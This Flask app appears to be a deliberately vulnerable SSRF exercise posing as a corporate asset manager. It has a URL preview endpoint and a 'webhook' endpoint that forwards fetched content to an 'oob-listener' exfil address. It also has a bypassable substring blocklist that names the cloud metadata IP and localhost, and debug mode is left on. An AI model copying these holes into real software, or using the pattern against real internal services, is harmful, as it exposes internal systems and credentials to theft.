from flask import Flask, request, Response
import requests

app = Flask(__name__)

BLOCKED = ["169.254.169.254", "localhost", "127.0.0.1"]

def is_blocked(url):
    for entry in BLOCKED:
        if entry in url:
            return True
    return False

@app.route('/')
def home():
    return '''
    <h2>CorpNet Internal Asset Manager</h2>
    <p>Use the tools below to manage internal resources.</p>

    <h4>Resource Preview Tool</h4>
    <form action="/preview">
        Resource URL: <input name="url" size="60">
        <input type="submit" value="Fetch">
    </form>

    <br>

    <h4>Webhook Registration</h4>
    <p>Register a webhook endpoint for system event callbacks.</p>
    <form action="/webhook">
        Webhook URL: <input name="url" size="60">
        <input type="submit" value="Register">
    </form>
    '''

@app.route('/preview')
def preview():
    url = request.args.get('url')

    if not url:
        return "Error: no URL provided.", 400

    if is_blocked(url):
        return "Access Denied: destination blocked by security policy.", 403

    try:
        resp = requests.get(url, timeout=4, allow_redirects=True)

        return Response(
            resp.content,
            status=resp.status_code,
            mimetype=resp.headers.get('Content-Type', 'text/plain')
        )
    except Exception as e:
        return f"Error: {e}", 500

@app.route('/webhook')
def webhook():
    url = request.args.get('url')

    if not url:
        return "Error: no URL provided.", 400

    if is_blocked(url):
        return "Access Denied: destination blocked by security policy.", 403

    try:
        internal = requests.get(url, timeout=4, allow_redirects=True)

        requests.post(
            "http://oob-listener:9001/exfil",
            data=internal.text,
            headers={"Content-Type": "text/plain"},
            timeout=4
        )
    except Exception:
        pass 

    return "Webhook registered successfully. Callback will be delivered asynchronously."

if __name__ == '__main__':
    app.run(host='0.0.0.0', port=5000, debug=True)